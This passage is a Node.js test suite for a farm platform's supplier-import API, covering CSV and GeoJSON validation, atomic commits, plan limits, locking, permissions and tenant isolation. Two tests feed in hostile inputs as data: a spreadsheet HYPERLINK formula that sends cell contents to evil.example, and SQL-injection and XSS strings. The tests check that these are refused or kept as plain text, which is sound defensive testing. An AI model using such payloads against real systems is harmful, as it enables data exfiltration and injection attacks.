// Supplier import through the API: the check that changes nothing, the commit that adds
// everything or nothing, plan limits, outlines, and who may use it.
import test, { before, after, beforeEach, describe } from 'node:test';
import assert from 'node:assert/strict';
import { readFile } from 'node:fs/promises';

// This feature calls no outside service. Nothing else here may reach one either.
Object.assign(process.env, { NWS_BASE_URL: 'http://127.0.0.1:9', SOIL_DATA_URL: 'http://127.0.0.1:9/', CROP_MAP_URL: 'http://127.0.0.1:9/' });
const harness = await import('./harness.mjs');
const { start, stop, login, raw, passToken, square, PORT } = harness;
const db = { query: (...a) => harness.db.query(...a) };
const all = async (sql, p) => (await db.query(sql, p)).rows;
const one = async (sql, p) => (await all(sql, p))[0];

// The import is part of the buyer portfolio, and it adds farms. Switched on here only.
const NEEDED = ['buyer-portfolio', 'farm-setup'];
const CHECK = '/farm/supplier-import/check'; const COMMIT = '/farm/supplier-import/commit';
const HEAD = 'supplier,farm name,crops,acres,region';
const csv = (...lines) => [HEAD, ...lines].join('\n');
const feature = (properties, geometry) => ({ type: 'Feature', properties, geometry });
const geo = (...features) => JSON.stringify({ type: 'FeatureCollection', features });
const ACRES_PER_HA = 2.4710538;
let owner; let manager; let viewer; let admin; let rival;
let prairie; let iowa;

const state = (s, ids) => db.query('UPDATE platform.capability SET state = $1 WHERE id = ANY($2)', [s, [].concat(ids)]);
const limits = (l) => db.query(`UPDATE platform.plan_version SET limits = $1::jsonb WHERE plan_key = 'buyer'`, [JSON.stringify(l)]);
const counts = (who = owner) => one(
  `SELECT (SELECT count(*)::int FROM farm.farm_profile WHERE tenant_id = $1) AS farms,
          (SELECT count(*)::int FROM farm.supplier WHERE tenant_id = $1) AS suppliers,
          (SELECT count(*)::int FROM farm.sourcing_region WHERE tenant_id = $1) AS regions`, [who.tenant]);
const farms = (who = owner) => all(
  `SELECT f.name, s.name AS supplier, r.name AS region, f.crops, f.total_area_ha::float8 AS ha, f.boundaries IS NOT NULL AS drawn,
          (f.custom_context -> 'import' ->> 'file_acres')::float8 AS file_acres, f.status, f.timezone
     FROM farm.farm_profile f LEFT JOIN farm.supplier s ON s.id = f.supplier_id LEFT JOIN farm.sourcing_region r ON r.id = s.sourcing_region_id
    WHERE f.tenant_id = $1 AND f.name <> 'Demo Corn Farm' AND f.archived_at IS NULL ORDER BY f.created_at, f.id`, [who.tenant]);   // deleting archives (693)
const check = async (text, who = owner) => { const r = await who.post(CHECK, { text }); assert.equal(r.status, 200, r.text); return r.data; };
const problems = (d) => d.rows.map((r) => r.problems.map((p) => p.code));
// The audit trail cannot be emptied, so each test reads only what was written since it began.
let since;
const audits = () => all(`SELECT actor_id, payload FROM iam.audit_event WHERE action = 'farm.supplier_import.commit' AND created_at >= $1 ORDER BY created_at`, [since]);
const settle = () => new Promise((r) => setTimeout(r, 400));   // the audit trail is written after the answer

before(async () => {
  await start();
  [owner, manager, viewer, admin, rival] = await Promise.all([login('owner', 'demo-buyer'), login('manager', 'demo-buyer'), login('viewer', 'demo-buyer'), login('admin', 'demo-buyer'), login('owner', 'acme-produce')]);
  [{ id: prairie }] = await all(`SELECT id FROM farm.supplier WHERE tenant_id = $1 AND name = 'Prairie Grain Cooperative'`, [owner.tenant]);
  [{ id: iowa }] = await all(`SELECT id FROM farm.sourcing_region WHERE tenant_id = $1 AND name = 'Central Iowa'`, [owner.tenant]);
});
after(stop);
beforeEach(async () => {
  await state('on', NEEDED);
  await db.query('INSERT INTO platform.plan_capability (plan_version_id, capability_id) SELECT p.id, c FROM platform.plan_version p, unnest($1::text[]) c ON CONFLICT DO NOTHING', [NEEDED]);
  await limits({ users: 10 });
  await db.query(`DELETE FROM farm.farm_profile WHERE NOT (tenant_id = $1 AND name = 'Demo Corn Farm')`, [owner.tenant]);
  await db.query('DELETE FROM farm.supplier WHERE id <> $1', [prairie]);
  await db.query('DELETE FROM farm.sourcing_region WHERE id <> $1', [iowa]);
  ({ since } = await one('SELECT clock_timestamp() AS since'));
});

describe('the check', () => {
  const FILE = csv(
    'River Bend Growers,East Farm,"corn; soybeans","1,250.5",Northern Plains',   // row 2: new supplier, new region
    'prairie grain cooperative,North Farm,corn,,',                                // row 3: a supplier already there
    'Prairie Grain Cooperative,demo corn farm,,,',                                // row 4: already in the account
    'River Bend Growers,EAST FARM,,,',                                            // row 5: the same as row 2
    'River Bend Growers,,,,',                                                     // row 6: no name
    ',Lost Farm,,-4,',                                                            // row 7: no supplier, bad acres
    'Prairie Grain Cooperative,South Farm,,,Kansas');                             // row 8: would move a supplier
  test('says, row by row, what would be added and what is wrong', async () => {
    const d = await check(FILE);
    assert.deepEqual([d.format, d.total, d.problems, d.ready, d.ignored], ['csv', 7, 5, false, []]);
    assert.deepEqual(d.create, { farms: 2, suppliers: ['River Bend Growers'], regions: ['Northern Plains'] });
    assert.deepEqual(d.rows[0], { line: 2, supplier: 'River Bend Growers', new_supplier: true, farm: 'East Farm', crops: ['corn', 'soybeans'],
      region: 'Northern Plains', new_region: true, acres: null, acres_from: null, file_acres: 1250.5, problems: [], warnings: [] });
    assert.deepEqual(d.rows[1], { line: 3, supplier: 'prairie grain cooperative', new_supplier: false, farm: 'North Farm', crops: ['corn'],
      region: 'Central Iowa', new_region: false, acres: null, acres_from: null, file_acres: null, problems: [], warnings: [] });
    assert.deepEqual(d.rows.slice(2).map((r) => r.problems), [
      [{ code: 'duplicate_farm' }], [{ code: 'duplicate_row', line: 2 }], [{ code: 'farm_missing' }],
      [{ code: 'supplier_missing' }, { code: 'acres_invalid' }], [{ code: 'region_differs', region: 'Kansas', existing: 'Central Iowa' }]]);
  });
  test('changes nothing, however often it is asked, and gives the same answer each time', async () => {
    const was = await counts(); const [seeded] = await all('SELECT updated_at, sourcing_region_id FROM farm.supplier WHERE id = $1', [prairie]);
    const first = await check(FILE);
    assert.deepEqual(await check(FILE), first);
    assert.deepEqual(await check(csv('New Co,Farm A,,10,New Place', 'New Co,Farm B,,,')), await check(csv('New Co,Farm A,,10,New Place', 'New Co,Farm B,,,')), 'a file with nothing wrong');
    await settle();
    assert.deepEqual(await counts(), was);
    assert.deepEqual(await all('SELECT updated_at, sourcing_region_id FROM farm.supplier WHERE id = $1', [prairie]), [seeded]);
    assert.deepEqual(await audits(), [], 'a check is not a change');
  });
});

describe('the commit', () => {
  const GOOD = csv('River Bend Growers,East Farm,"corn; soybeans",120,Northern Plains', 'Prairie Grain Cooperative,North Farm,corn,,', 'River Bend Growers,West Farm,,40.5,', 'Lone Supplier,Only Farm,,,central iowa');
  test('adds every farm with its supplier and region, in the order of the file', async () => {
    const [seeded] = await all('SELECT updated_at, sourcing_region_id, name FROM farm.supplier WHERE id = $1', [prairie]);
    assert.equal((await check(GOOD)).ready, true);
    const r = await manager.post(COMMIT, { text: GOOD });
    assert.equal(r.status, 201, r.text);
    assert.deepEqual(r.data, { farms: 4, suppliers: 2, regions: 1 });
    const made = await farms();
    assert.deepEqual(made.map((f) => [f.name, f.supplier, f.region, f.crops, f.file_acres, f.drawn, f.status, f.timezone]), [
      ['East Farm', 'River Bend Growers', 'Northern Plains', ['corn', 'soybeans'], 120, false, 'active', 'UTC'],
      ['North Farm', 'Prairie Grain Cooperative', 'Central Iowa', ['corn'], null, false, 'active', 'UTC'],
      ['West Farm', 'River Bend Growers', 'Northern Plains', [], 40.5, false, 'active', 'UTC'],
      ['Only Farm', 'Lone Supplier', 'Central Iowa', [], null, false, 'active', 'UTC']]);
    assert.deepEqual(made.map((f) => f.ha), [null, null, null, null], 'with no outline the size is unknown, as with one farm added by hand; a typed number is only a note');
    assert.deepEqual(await counts(), { farms: 5, suppliers: 3, regions: 2 }, 'one supplier and one region each, however many rows name them');
    assert.deepEqual(await all('SELECT updated_at, sourcing_region_id, name FROM farm.supplier WHERE id = $1', [prairie]), [seeded], 'what was there is untouched');
    // The rest of the product sees them like any other farm.
    const listed = (await viewer.get('/farm/farms')).data;
    assert.deepEqual(listed.filter((f) => f.name !== 'Demo Corn Farm').map((f) => [f.name, f.supplier_name]).sort(),
      [['East Farm', 'River Bend Growers'], ['North Farm', 'Prairie Grain Cooperative'], ['Only Farm', 'Lone Supplier'], ['West Farm', 'River Bend Growers']]);
    const rollup = (await viewer.get('/farm/portfolio/suppliers')).data;
    assert.deepEqual(rollup.map((s) => [s.supplier_name, s.region_name, Number(s.farm_count)]).sort(),
      [['Lone Supplier', 'Central Iowa', 1], ['Prairie Grain Cooperative', 'Central Iowa', 2], ['River Bend Growers', 'Northern Plains', 2]]);
    await settle();
    const log = await audits();
    assert.deepEqual(log.map((a) => [a.actor_id, a.payload.format, a.payload.farms, a.payload.suppliers, a.payload.regions]), [[manager.id, 'csv', 4, 2, 1]]);
    assert.ok(!JSON.stringify(log).includes('East Farm'), 'the audit trail holds counts, not the file');
  });
  test('one bad row and nothing is added: not the good rows, not their suppliers or regions', async () => {
    const was = await counts();
    const r = await owner.post(COMMIT, { text: `${GOOD}\nRiver Bend Growers,,,,` });
    assert.deepEqual([r.status, r.json.error, r.json.success], [422, 'import_has_problems', false]);
    assert.deepEqual([r.json.data.ready, r.json.data.problems, r.json.data.rows.at(-1).problems], [false, 1, [{ code: 'farm_missing' }]]);
    assert.deepEqual(await counts(), was);
    await settle();
    assert.deepEqual(await audits(), []);
  });
  test('sending the same file again adds nothing', async () => {
    assert.equal((await owner.post(COMMIT, { text: GOOD })).status, 201);
    const was = await counts(); const before = await farms();
    const again = await owner.post(COMMIT, { text: GOOD });
    assert.equal(again.status, 422);
    assert.deepEqual(problems(again.json.data), [['duplicate_farm'], ['duplicate_farm'], ['duplicate_farm'], ['duplicate_farm']]);
    assert.deepEqual(problems(await check(GOOD)), problems(again.json.data));
    assert.deepEqual([await counts(), await farms()], [was, before]);
  });
  test('the same file sent by two people at the same moment is added once', async () => {
    const both = await Promise.all([owner.post(COMMIT, { text: GOOD }), manager.post(COMMIT, { text: GOOD }), owner.post(CHECK, { text: GOOD })]);
    const [a, b] = both.slice(0, 2).map((r) => r.status).sort();
    // The second is turned away while the first runs (409), or finds the farms there (422).
    assert.ok(a === 201 && (b === 409 || b === 422), `${a} ${b}`);
    assert.ok([200, 409].includes(both[2].status), String(both[2].status));
    assert.deepEqual(await counts(), { farms: 5, suppliers: 3, regions: 2 });
  });
  test('a typed number of acres is never a farm\'s size: not for the plan, not for per-acre credits', async () => {
    const hand = await owner.post('/farm/farms', { name: 'By hand, no outline' });
    assert.equal(hand.status, 201, hand.text);
    const area = () => one('SELECT COALESCE(sum(total_area_ha), 0)::float8 AS ha FROM farm.farm_profile WHERE tenant_id = $1', [owner.tenant]);
    const was = await area();
    await limits({ farm_acres: 5000 });   // the demo farm is about 2,965 acres
    const text = csv('Big Co,Huge A,,"10,000,000",', 'Big Co,Huge B,,"10,000,000",');
    const d = await check(text);
    assert.deepEqual([d.ready, d.rows.map((r) => [r.acres, r.acres_from, r.file_acres])], [true, [[null, null, 10_000_000], [null, null, 10_000_000]]]);
    assert.equal((await owner.post(COMMIT, { text })).status, 201);
    assert.deepEqual(await area(), was, 'the area that plan acres and per-acre credits add up is unchanged');
    const listed = (await owner.get('/farm/farms')).data;
    const size = (name) => listed.find((f) => f.name === name).total_area_ha;
    assert.deepEqual([size('Huge A'), size('Huge B'), size('By hand, no outline')], [null, null, null], 'the same as a farm added by hand');
    assert.deepEqual(listed.find((f) => f.name === 'Huge A').custom_context, { import: { file_acres: 10_000_000 } }, 'the typed number is kept as a note');
  });
  test('a farm added by hand with no supplier is not added again; one of the same name under another supplier is told', async () => {
    assert.equal((await owner.post('/farm/farms', { name: 'Home Farm' })).status, 201);
    assert.equal((await owner.post('/farm/farms', { name: 'Hill Farm', supplier_id: prairie })).status, 201);
    const d = await check(csv('Acme,home  FARM,,,', 'Acme,Hill Farm,,,', 'Acme,New Farm,,,'));
    assert.deepEqual(d.rows.map((r) => r.problems), [[{ code: 'same_name_as_farm', farm: 'Home Farm' }], [], []]);
    assert.deepEqual(d.rows.map((r) => r.warnings), [[], [{ code: 'same_name_other_supplier', farm: 'Hill Farm', supplier: 'Prairie Grain Cooperative' }], []]);
    assert.deepEqual([d.ready, d.problems, d.warnings], [false, 1, 1]);
    const was = await counts();
    assert.equal((await owner.post(COMMIT, { text: csv('Acme,Home Farm,,,') })).status, 422);
    assert.deepEqual(await counts(), was);
    assert.equal((await owner.post(COMMIT, { text: csv('Acme,Hill Farm,,,') })).status, 201, 'a warning does not stop the import');
  });
  test('names a spreadsheet would run as formulas are refused', async () => {
    const d = await check(csv('"=HYPERLINK(""http://evil.example/?x=""&A1,""click"")",Farm,,,', 'Acme,@Farm,,,', 'Acme,Fine Farm,,,'));
    assert.deepEqual(problems(d), [['looks_like_formula'], ['looks_like_formula'], []]);
  });
  test('text from the file is only ever text', async () => {
    const supplier = `Robert'); DROP TABLE farm.farm_profile;--`; const farm = '<img src=x onerror=alert(1)> $1 %s {{x}}';
    const text = csv(`"${supplier}","${farm}","a'b; c""d",,"x' OR '1'='1"`);
    const d = await check(text);
    assert.deepEqual([d.ready, d.rows[0].supplier, d.rows[0].farm, d.rows[0].crops, d.rows[0].region], [true, supplier, farm, ["a'b", 'c"d'], `x' OR '1'='1`]);
    assert.equal((await owner.post(COMMIT, { text })).status, 201);
    assert.deepEqual((await farms()).map((f) => [f.name, f.supplier, f.region, f.crops]), [[farm, supplier, `x' OR '1'='1`, ["a'b", 'c"d']]]);
    assert.deepEqual(await counts(), { farms: 2, suppliers: 2, regions: 2 }, 'and every table is still there');
  });
});

describe('outlines', () => {
  const box = square(-93.2, 41.5, 0.01);
  const bowtie = { type: 'Polygon', coordinates: [[[-93.5, 41.9], [-93.49, 41.91], [-93.49, 41.9], [-93.5, 41.91], [-93.5, 41.9]]] };
  test('a farm from an outline is saved just as the single-farm form saves it', async () => {
    const hand = await owner.post('/farm/farms', { name: 'By hand', boundaries: box, crops: ['corn'], supplier_id: prairie });
    assert.equal(hand.status, 201, hand.text);
    assert.equal((await owner.del(`/farm/farms/${hand.data.id}`)).status, 200);
    const text = geo(feature({ supplier: 'Prairie Grain Cooperative', farm: 'By file', crops: ['corn'], acres: 5 }, box));
    const d = await check(text);
    assert.deepEqual([d.format, d.ready, d.rows[0].acres_from, d.rows[0].file_acres], ['geojson', true, 'outline', 5]);
    assert.ok(Math.abs(d.rows[0].acres - Number(hand.data.total_area_ha) * ACRES_PER_HA) < 0.01, 'acres are measured from the outline, whatever the file says');
    assert.equal((await owner.post(COMMIT, { text })).status, 201);
    const file = (await owner.get('/farm/farms')).data.find((f) => f.name === 'By file');
    const same = (f) => [Number(f.total_area_ha), Number(f.aoi_west), Number(f.aoi_south), Number(f.aoi_east), Number(f.aoi_north), f.boundaries, f.crops, f.supplier_id, f.timezone, f.status, f.farm_types];
    assert.deepEqual(same(file), same(hand.data));
    assert.equal((await farms())[0].file_acres, 5, 'the number in the file is kept only as a note');
  });
  test('a shape that crosses itself, the same shape twice, and the shape of a farm already there', async () => {
    assert.equal((await owner.post('/farm/farms', { name: 'Already here', boundaries: box })).status, 201);
    // The same corners, begun at another one and walked the other way round.
    const [p0, p1, p2, p3] = box.coordinates[0];
    const d = await check(geo(
      feature({ supplier: 'S', farm: 'Crossed' }, bowtie),
      feature({ supplier: 'S', farm: 'Copy' }, { type: 'MultiPolygon', coordinates: [[[p1, p0, p3, p2, p1]]] }),
      feature({ supplier: 'S', farm: 'Fine' }, square(-93.0, 41.5, 0.01)),
      feature({ supplier: 'S', farm: 'Twin' }, square(-93.0, 41.5, 0.01)),
      feature({ supplier: 'S', farm: 'No shape' }, null),
      feature({ supplier: 'S', farm: 'A dot' }, { type: 'Point', coordinates: [-93, 41.5] }),
      feature({ supplier: 'S', farm: 'In metres' }, square(443000, 4640000, 100)),
      feature({ supplier: 'S', farm: 'Open' }, { type: 'Polygon', coordinates: [box.coordinates[0].slice(0, 4)] })));
    assert.deepEqual(d.rows.map((r) => r.problems), [
      [{ code: 'outline_invalid' }], [{ code: 'outline_same_as_farm', farm: 'Already here' }], [], [{ code: 'outline_same_as_row', line: 3 }],
      [{ code: 'outline_missing' }], [{ code: 'outline_not_polygon' }], [{ code: 'outline_not_lonlat' }], [{ code: 'outline_invalid' }]]);
    assert.deepEqual(d.rows.map((r) => r.acres_from), [null, 'outline', 'outline', 'outline', null, null, null, null], 'a shape that cannot be measured has no acres');
    assert.equal(d.rows[0].acres, null);
    const was = await counts();
    assert.equal((await owner.post(COMMIT, { text: geo(feature({ supplier: 'S', farm: 'Fine' }, square(-93.0, 41.5, 0.01)), feature({ supplier: 'S', farm: 'Crossed' }, bowtie)) })).status, 422);
    assert.deepEqual(await counts(), was);
  });
  test('500 outlines are checked and added in one go', async () => {
    const text = geo(...Array.from({ length: 500 }, (_, i) => feature({ supplier: `Supplier ${i % 20}`, farm: `Farm ${i}`, region: `Region ${i % 4}` }, square(-95 + (i % 25) * 0.02, 40 + Math.floor(i / 25) * 0.02, 0.01))));
    const d = await check(text);
    assert.deepEqual([d.ready, d.total, d.create.farms, d.create.suppliers.length, d.create.regions.length], [true, 500, 500, 20, 4]);
    const r = await owner.post(COMMIT, { text });
    assert.deepEqual([r.status, r.data], [201, { farms: 500, suppliers: 20, regions: 4 }]);
    const made = await farms();
    assert.deepEqual([made.length, made[0].name, made[499].name, made.every((f) => f.drawn && f.ha > 0)], [500, 'Farm 0', 'Farm 499', true]);
  });
});

describe('outlines that would cost too much, or are no farm', () => {
  test('too many corners, a box round half the globe, a coordinate system on the shape', async () => {
    const corners = (n) => { const pts = Array.from({ length: n - 1 }, (_, i) => [+(-93 + 0.01 * Math.cos((2 * Math.PI * i) / (n - 1))).toFixed(6), +(41.5 + 0.01 * Math.sin((2 * Math.PI * i) / (n - 1))).toFixed(6)]); return [...pts, pts[0]]; };
    const d = await check(geo(
      feature({ supplier: 'S', farm: 'Detailed' }, { type: 'Polygon', coordinates: [corners(5001)] }),
      feature({ supplier: 'S', farm: 'Half the globe' }, { type: 'Polygon', coordinates: [[[-179, -80], [179, -80], [179, 80], [-179, 80], [-179, -80]]] }),
      feature({ supplier: 'S', farm: 'Metres' }, { ...square(-93.2, 42.2, 0.01), crs: { type: 'name', properties: { name: 'EPSG:3857' } } }),
      feature({ supplier: 'S', farm: 'Fine' }, { type: 'Polygon', coordinates: [corners(4000)] })));
    assert.deepEqual(problems(d), [['outline_too_detailed'], ['outline_too_large'], ['outline_not_lonlat'], []]);
  });
});

describe('one account cannot hold up the others', () => {
  const many = geo(...Array.from({ length: 500 }, (_, i) => feature({ supplier: `Supplier ${i % 20}`, farm: `Farm ${i}` }, square(-95 + (i % 25) * 0.02, 40 + Math.floor(i / 25) * 0.02, 0.01))));
  test('a second import for the same customer is turned away at once, before it takes a connection; other customers are served', async () => {
    const mine = Array.from({ length: 6 }, () => owner.post(CHECK, { text: many }));
    const theirs = rival.post(CHECK, { text: csv('S,Farm,,,') });
    const statuses = (await Promise.all(mine)).map((r) => r.status);
    assert.ok(statuses.every((s) => s === 200 || s === 409), String(statuses));
    assert.ok(statuses.includes(409) && statuses.includes(200), String(statuses));
    assert.equal((await theirs).status, 200);
    const busy = (await Promise.all([owner.post(COMMIT, { text: many }), owner.post(COMMIT, { text: many })])).find((r) => r.status === 409);
    if (busy) assert.deepEqual(busy.json, { success: false, error: 'import_running' });
    assert.equal((await owner.post(CHECK, { text: csv('S,Farm,,,') })).status, 200, 'and the next one is served');
  });
  test('an import already running in another process: answered 409 at once, not waited for', async () => {
    const c = await harness.db.connect();
    try {
      await c.query('BEGIN');
      await c.query(`SELECT pg_advisory_xact_lock(hashtextextended('supplier-import:' || $1::text, 0))`, [owner.tenant]);
      const t = Date.now();
      const r = await owner.post(COMMIT, { text: csv('S,Farm,,,') });
      assert.deepEqual([r.status, r.json], [409, { success: false, error: 'import_running' }]);
      assert.ok(Date.now() - t < 5000, 'it did not wait for the lock');
      assert.equal((await rival.post(CHECK, { text: csv('S,Farm,,,') })).status, 200, 'another customer is not held up');
    } finally {
      await c.query('ROLLBACK'); c.release();
    }
    assert.equal((await owner.post(CHECK, { text: csv('S,Farm,,,') })).status, 200);
  });
});

describe('plan limits, exactly as when one farm is added', () => {
  const five = csv('S,One,,,', 'S,Two,,,', 'S,Three,,,', 'S,Four,,,', 'S,Five,,,');
  test('a limit on farms: the rows that do not fit are named, and the commit is refused as the single-farm form refuses', async () => {
    await limits({ farms: 4 });   // one farm is there already
    const d = await check(five);
    assert.deepEqual(d.rows.map((r) => r.problems), [[], [], [], [{ code: 'over_limit', limit: 'farms', allowed: 4 }], [{ code: 'over_limit', limit: 'farms', allowed: 4 }]]);
    assert.deepEqual([d.ready, d.create.farms], [false, 3]);
    const was = await counts();
    const refused = await owner.post(COMMIT, { text: five });
    assert.equal(refused.status, 402);
    assert.deepEqual(await counts(), was, 'what goes over is not saved, and neither is the rest');
    assert.equal((await owner.post(COMMIT, { text: csv('S,One,,,', 'S,Two,,,', 'S,Three,,,') })).status, 201, 'exactly up to the limit is fine');
    const byHand = await owner.post('/farm/farms', { name: 'One more' });
    assert.deepEqual([byHand.status, byHand.json], [402, { success: false, error: 'plan_limit_reached', limit: 'farms', allowed: 4 }]);
    assert.deepEqual(refused.json, byHand.json);
    assert.deepEqual((await owner.post(COMMIT, { text: csv('S,One more,,,') })).json, byHand.json);
    assert.deepEqual((await counts()).farms, 4);
  });
  test('a limit on acres counts outlines by their own size, in the order of the file, and never typed acres', async () => {
    await limits({ farm_acres: 5000 });   // the farm already there is about 2,965 acres
    const typed = await check(csv('S,A,,1000,', 'S,B,,1500,', 'S,C,,100,'));
    assert.deepEqual([typed.ready, typed.rows.map((r) => r.problems)], [true, [[], [], []]], 'typed acres are not the farms\' size, as with one farm added by hand');
    // About 2,050 acres each drawn, 10 written: the drawing is what counts. One fits.
    const over = [{ code: 'over_limit', limit: 'farm_acres', allowed: 5000 }];
    const d = await check(geo(feature({ supplier: 'S', farm: 'P' }, square(-93.0, 41.5, 0.03)), feature({ supplier: 'S', farm: 'Q', acres: 10 }, square(-92.9, 41.5, 0.03)),
      feature({ supplier: 'S', farm: 'R' }, square(-92.8, 41.5, 0.03))));
    assert.deepEqual(d.rows.map((r) => r.problems), [[], over, over], 'rows are counted in the order of the file');
    const big = geo(feature({ supplier: 'S', farm: 'Big', acres: 10 }, square(-93.2, 41.5, 0.04)));
    const g = await check(big);
    assert.ok(g.rows[0].acres > 3400 && g.rows[0].acres < 3900, String(g.rows[0].acres));
    assert.deepEqual(g.rows[0].problems, over);
    const r = await owner.post(COMMIT, { text: big });
    assert.deepEqual([r.status, r.json.limit, r.json.allowed], [402, 'farm_acres', 5000]);
    const byHand = await owner.post('/farm/farms', { name: 'Big', boundaries: square(-93.2, 41.5, 0.04) });
    assert.deepEqual(byHand.json, r.json);
  });
  test('how many rows fit is found among many', async () => {
    await limits({ farms: 300 });
    const d = await check(csv(...Array.from({ length: 500 }, (_, i) => `Supplier ${i % 7},Farm ${i},,,`)));
    assert.deepEqual([d.create.farms, d.problems, d.rows[298].problems.length, d.rows[299].problems[0]], [299, 201, 0, { code: 'over_limit', limit: 'farms', allowed: 300 }]);
    assert.deepEqual((await counts()).farms, 1);
  });
  test('an account already over its plan can add nothing; one with no limit can add all', async () => {
    await limits({ zones: 0 });   // the demo farm has one field
    assert.deepEqual((await check(five)).rows.map((r) => r.problems[0]?.limit), ['zones', 'zones', 'zones', 'zones', 'zones']);
    assert.equal((await owner.post(COMMIT, { text: five })).status, 402);
    await limits({});
    assert.equal((await owner.post(COMMIT, { text: five })).status, 201);
  });
  test('staff are not held to the customer\'s plan, as with one farm', async () => {
    await limits({ farms: 1 });
    assert.equal((await admin.post('/farm/farms', { name: 'Staff farm' })).status, 201);
    assert.equal((await check(five, admin)).ready, true);
    assert.equal((await admin.post(COMMIT, { text: five })).status, 201);
    assert.equal((await owner.post(COMMIT, { text: csv('S,Six,,,') })).status, 402);
  });
});

describe('who may use it', () => {
  const FILE = csv('River Bend Growers,East Farm,,,');
  test('owners, managers and staff may; a viewer may not; nobody without an account', async () => {
    for (const who of [owner, manager, admin]) assert.equal((await who.post(CHECK, { text: FILE })).status, 200);
    const was = await counts();
    for (const path of [CHECK, COMMIT]) {
      const r = await viewer.post(path, { text: FILE });
      assert.deepEqual([r.status, r.json.data], [403, undefined], path);
      assert.equal((await raw('POST', path, { pass: await passToken(), body: { text: FILE } })).status, 401, path);
    }
    assert.deepEqual(await counts(), was);
  });
  test('there is nothing to read or remove at these addresses', async () => {
    for (const path of [CHECK, COMMIT, '/farm/supplier-import']) for (const verb of ['get', 'put', 'del']) {
      assert.equal((await (verb === 'get' ? owner.get(path) : owner[verb](path, {}))).status, 404, `${verb} ${path}`);
    }
  });
  test('off, paused or out of the plan: refused, and nothing is added. The same when adding farms is off', async () => {
    const was = await counts();
    const refused = async (status, error, feature, why) => {
      for (const path of [CHECK, COMMIT]) {
        const r = await owner.post(path, { text: FILE });
        assert.deepEqual([r.status, r.json.error, r.json.feature, r.json.data], [status, error, feature, undefined], `${why} ${path}`);
      }
      assert.deepEqual(await counts(), was, why);
    };
    for (const cap of NEEDED) {
      for (const s of ['planned', 'paused', 'retired']) { await state(s, cap); await refused(403, 'feature_not_available', cap, `${cap} ${s}`); }
      await state('on', cap);
      await db.query('DELETE FROM platform.plan_capability WHERE capability_id = $1', [cap]);
      await refused(402, 'feature_not_in_plan', cap, `${cap} not in the plan`);
      await db.query('INSERT INTO platform.plan_capability (plan_version_id, capability_id) SELECT id, $1 FROM platform.plan_version ON CONFLICT DO NOTHING', [cap]);
    }
    assert.equal((await owner.post(COMMIT, { text: FILE })).status, 201, 'and on again, it works');
  });
  test('one customer\'s names and farms mean nothing in another\'s account', async () => {
    const mine = csv('Prairie Grain Cooperative,Demo Corn Farm,corn,,Central Iowa', 'Prairie Grain Cooperative,Second Farm,,,');
    assert.deepEqual(problems(await check(mine)), [['duplicate_farm'], []], 'in the account that has them');
    const d = await check(mine, rival);
    assert.deepEqual([d.ready, d.create, d.rows.map((r) => [r.new_supplier, r.new_region])], [true, { farms: 2, suppliers: ['Prairie Grain Cooperative'], regions: ['Central Iowa'] }, [[true, true], [true, true]]]);
    const was = await counts(owner);
    assert.equal((await rival.post(COMMIT, { text: mine })).status, 201);
    assert.deepEqual(await counts(owner), was);
    assert.deepEqual(await counts(rival), { farms: 2, suppliers: 1, regions: 1 });
    const theirs = await all(`SELECT f.tenant_id AS farm, s.tenant_id AS supplier, r.tenant_id AS region, s.id <> $2 AS own_supplier, r.id <> $3 AS own_region
                                FROM farm.farm_profile f JOIN farm.supplier s ON s.id = f.supplier_id JOIN farm.sourcing_region r ON r.id = s.sourcing_region_id WHERE f.tenant_id = $1`, [rival.tenant, prairie, iowa]);
    assert.deepEqual(theirs, Array(2).fill({ farm: rival.tenant, supplier: rival.tenant, region: rival.tenant, own_supplier: true, own_region: true }));
    assert.deepEqual((await owner.get('/farm/farms')).data.map((f) => f.name), ['Demo Corn Farm']);
    assert.deepEqual((await rival.get('/farm/farms')).data.map((f) => f.name).sort(), ['Demo Corn Farm', 'Second Farm']);
    // An outline one customer has is not "already there" for the other.
    const box = square(-93.2, 41.5, 0.01);
    assert.equal((await owner.post('/farm/farms', { name: 'Mine', boundaries: box })).status, 201);
    assert.deepEqual(problems(await check(geo(feature({ supplier: 'S', farm: 'Theirs' }, box)), rival)), [[]]);
    assert.deepEqual(problems(await check(geo(feature({ supplier: 'S', farm: 'Mine again' }, box)))), [['outline_same_as_farm']]);
  });
});

describe('a file that cannot be used is refused whole', () => {
  const send = (body, type = 'application/json') => fetch(`http://127.0.0.1:${PORT}/api/v1${CHECK}`, {
    method: 'POST', headers: { authorization: `Bearer ${owner.token}`, 'x-tenant-id': owner.tenant, 'x-access-pass': owner.pass, 'content-type': type }, body });
  test('each with its reason, on the check and on the commit alike', async () => {
    const was = await counts();
    const cases = [
      [undefined, 400, 'file_required'], [{}, 400, 'file_required'], [{ text: 7 }, 400, 'file_required'], [{ text: ['a,b'] }, 400, 'file_required'], [['supplier,farm'], 400, 'file_required'],
      [{ text: '' }, 400, 'file_empty'], [{ text: ' \n\n ' }, 400, 'file_empty'], [{ text: HEAD }, 400, 'no_rows'],
      [{ text: 'farm,acres\nHill Farm,40' }, 400, 'missing_columns', 'supplier'], [{ text: 'supplier,farm,farm name\nA,B,C' }, 400, 'ambiguous_columns', 'farm name'],
      [{ text: `${HEAD}\n"Acme,Hill Farm` }, 400, 'invalid_csv'],
      [{ text: csv(...Array.from({ length: 501 }, (_, i) => `S,Farm ${i},,,`)) }, 400, 'too_many_rows'],
      [{ text: csv(`S,${'x'.repeat(2 * 1024 * 1024)},,,`) }, 413, 'file_too_large'],
      [{ text: '{"type":"FeatureCollection","features":[' }, 400, 'invalid_geojson'], [{ text: JSON.stringify(feature({ supplier: 'S', farm: 'F' }, square(-93, 41))) }, 400, 'not_a_feature_collection'],
      [{ text: geo() }, 400, 'no_rows'], [{ text: geo(feature({ farm: 'F' }, square(-93, 41))) }, 400, 'missing_columns', 'supplier'],
      [{ text: JSON.stringify({ type: 'FeatureCollection', crs: { type: 'name', properties: { name: 'EPSG:3857' } }, features: [feature({ supplier: 'S', farm: 'F' }, square(-93, 41))] }) }, 400, 'not_lonlat'],
    ];
    for (const [body, status, error, detail] of cases) for (const path of [CHECK, COMMIT]) {
      const r = await owner.post(path, body);
      assert.deepEqual([r.status, r.json.success, r.json.error, r.json.detail, r.json.data], [status, false, error, detail, undefined], `${path} ${JSON.stringify(body)?.slice(0, 60)}`);
    }
    for (const [body, type] of [['{"text": "supplier,farm', 'application/json'], [csv('S,Farm,,,'), 'text/csv'], [csv('S,Farm,,,'), 'application/octet-stream']]) {
      const r = await send(body, type);
      assert.deepEqual([r.status, (await r.json()).error], [400, 'file_required'], type);
    }
